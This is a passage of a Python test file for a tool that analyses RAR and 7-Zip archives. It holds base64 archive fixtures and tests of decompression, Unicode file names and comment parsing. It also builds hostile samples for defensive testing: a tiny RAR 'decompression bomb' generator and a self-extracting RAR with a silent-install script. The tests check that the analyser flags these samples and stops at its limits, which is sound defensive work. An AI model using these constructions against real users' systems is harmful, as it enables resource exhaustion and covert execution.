    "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"
    "PjlHMMQjQvAr5hjDjobeYYvr9Yg+OruYYxGgzvE=")
_RAR_2_LIMITS = (
    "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")


@pytest.mark.parametrize("data", [_RAR_2_SWITCHES, _RAR_2_LIMITS], ids=["switches", "limits"])
def test_every_corner_of_how_rar_2_packs_sound(data):
    found = _rar_contents(base64.b64decode(data))
    assert len(found) == 2 and all(sound for _, sound in found.values())


def test_a_window_that_lets_go_early_changes_nothing(monkeypatch):
    """Files have to be larger than those here for it to happen by itself."""
    monkeypatch.setattr(rarlz, "_SLACK", 100)
    monkeypatch.setattr(rarlz, "_PIECE", 300)
    files = _rar_files()
    for name, data in _RARS.items():
        found = _rar_contents(base64.b64decode(data))
        assert found and all(sound and got == files[n] for n, (got, sound) in found.items()), name
    gone, real = [], rarlz._Output.ready

    def ready(self, final=False):
        out = real(self, final)
        gone.append(self.gone)
        return out
    monkeypatch.setattr(rarlz._Output, "ready", ready)
    for data, window in ((_RARS["rar 2, solid"], 9000), (_RARS["rar 4, solid"], 14000), (_RARS["rar 5, solid"], 14000),
                         (_RAR_2_SWITCHES, 6000), (_RAR_2_LIMITS, 300)):
        monkeypatch.setattr(rarlz, "_WINDOW", window)
        gone.clear()
        found = _rar_contents(base64.b64decode(data))
        assert len(found) >= 2 and all(sound for _, sound in found.values()) and max(gone) > 100, window


def test_what_follows_the_end_of_the_data_waits_until_it_is_known_to_be_right(monkeypatch):
    monkeypatch.setattr(rarlz, "_SLACK", 100)
    out = rarlz._Output()
    out.file(100, False)
    out.window += b"certain"
    out.sure = len(out.window)
    out.window += b" or not"
    assert out.ready() == b"certain" and out.ready() == b""
    assert out.ready(final=True) == b" or not"
    # And still after what came before it was let go of.
    out.file(10, False)
    out.window += b"a" * 500
    out.sure = 450
    assert len(out.ready()) == 450 and out.gone == 440
    out.window += b"b" * 5
    assert out.ready() == b""
    assert out.ready(final=True) == b"a" * 50 + b"b" * 5


def _old_comment(text, version=20, method=0x30):
    """The start of a RAR 2 with a comment, which is inside its header."""
    block = struct.pack("<BHHHBBH", 0x75, 0, 13 + len(text), len(text), version, method, 0) + text
    head = struct.pack("<BHH", 0x73, 2, 15 + len(block)) + bytes(6) + struct.pack("<H", zlib.crc32(block) & 0xFFFF) + block
    return b"Rar!\x1a\x07\x00" + struct.pack("<H", zlib.crc32(head[:11]) & 0xFFFF) + head


def test_the_script_of_a_self_extracting_rar_2_is_read(write):
    files = _rar4_file("up.exe", _HELD, version=20)
    report = analyse(write("a.exe", _STUB + _old_comment(b"Setup=up.exe\r\nSilent=1\r\n") + files))
    assert _starts(report) == {"starts": 1, "silent": 1}
    assert _sha256_of(_HELD) in _hashes(report)
    old = analyse(write("b.rar", _old_comment(b"\x0f\x92\xe5", version=15, method=0x34) + files))
    assert "its comment is packed" in " ".join(old.thin().values()) and _sha256_of(_HELD) in _hashes(old)
    for wrong in (_old_comment(b"abc", method=0x20), _old_comment(b"abc").replace(b"\x75\0\0", b"\x76\0\0")):
        none = analyse(write("c.rar", wrong + files))
        assert [c.filename for c in none.children] == ["up.exe"]
    later = analyse(write("d.rar", _old_comment(b"some words", version=26) + _rar4_file("a.txt", b"abc", version=26)))
    assert [c.filename for c in later.children] == ["archive comment.txt", "a.txt"]
    archive = rar.Archive(io.BytesIO(base64.b64decode(_RARS["rar 2, solid"]).replace(b"\x14\x33", b"\x1a\x33")))
    assert {m.version for m in archive.members} == {2}


def test_a_file_of_rar_2_needs_its_size():
    data = _rar4([_rar4_file("a.txt", b"abc", version=20, method=0x33, size=0xFFFFFFFF), _rar4_file("b.txt", _TEXT, version=20)])
    archive, got = rar.Archive(io.BytesIO(data)), []
    for member, content in archive.contents(archive.readable, lambda: False):
        if member.name == "a.txt":
            with pytest.raises(ValueError, match="without its size"):
                content.readall()
        else:
            got.append(content.readall())
    assert got == [_TEXT]


def test_a_name_in_a_rar_4_is_read_in_unicode():
    """The name in the computer's own characters, and what to change in it."""
    coded = bytes((0x04, 0b00_01_10_11, ord("a"), 0x16, 0x2D, 0x4E, 0x01, 0b11_00_00_00, 0x80, 0x01))
    name = rar._name_4(b"abcdefgh\0" + coded, 0x200)
    assert name == "a\u0416\u4e2ddef" + chr(0x400 | ord("g") + 1) + chr(0x400 | ord("h") + 1)
    assert rar._name_4("\u00fc.txt".encode("cp437"), 0) == "\u00fc.txt"
    assert rar._name_4("\u0416.txt".encode("utf-8"), 0x200) == "\u0416.txt"
    assert rar._name_4(b"abc\0" + coded[:3], 0x200) == "a"


def test_a_rar_that_unpacks_to_far_more_than_it_is_stops_at_the_limit(write):
    """One code for the same long match again and again."""
    config = {**DEFAULT_CONFIG, "archive_max_member_bytes": 200_000}
    data = _rar_bomb(2000)
    assert len(data) < 2500
    started = time.monotonic()
    report = analyse(write("a.rar", data), config=config)
    assert report.children[0].size_bytes == 200_000 and time.monotonic() - started < 20
    assert "archive_max_member_bytes" in " ".join(report.thin().values())


def _rar_bomb(size):
    """RAR 5: one zero, then a match of 4,097 bytes for every three bits."""
    bits = []

    def put(value, count):
        bits.extend(value >> i & 1 for i in range(count - 1, -1, -1))
    for number in range(20):
        put({1: 1, 2: 2, 19: 2}.get(number, 0), 4)
    def lengths(row):
        at = 0
        while at < len(row):
            zeros = next((i for i in range(at, len(row)) if row[i]), len(row)) - at
            if zeros >= 11:
                put(0b11, 2)
                put(min(zeros, 138) - 11, 7)
                at += min(zeros, 138)
                continue
            assert row[at], "a short run of zeros"
            put({1: 0b0, 2: 0b10}[row[at]], row[at])
            at += 1
    codes = [0] * 306 + [0] * 64 + [0] * 16 + [0] * 44
    codes[0], codes[262 + 43], codes[306] = 1, 1, 1
    lengths(codes)
    put(0, 1)
    for _ in range(size * 8 // 11):
        put(1, 1)
        put(511, 9)
        put(0, 1)
    unused = -len(bits) % 8
    bits += [0] * unused
    body = bytes(int("".join(map(str, bits[i:i + 8])), 2) for i in range(0, len(bits), 8))
    flags = 0x80 | 0x40 | 1 << 3 | 7 - unused
    head = bytes((flags, 0x5A ^ flags ^ len(body) & 255 ^ len(body) >> 8)) + struct.pack("<H", len(body))
    return _rar5([_rar5_file("zeros.bin", head + body, file_flags=0, size=1 << 30, packing=1 << 7)])


def _wandering(size):
    """Bytes that keep changing what follows what, so that a model of them
    fills its memory and starts again."""
    chance, out = random.Random(45), bytearray()
    state = 1
    while len(out) < size:
        state = (state * 5 + int(chance.random() * 3)) % 4093
        out.append(state * 7 >> 4 & 63)
    return bytes(out)


#: Made with 7-Zip, with so small a model that it is full again and again.
_PPMD_7Z = (
    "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"
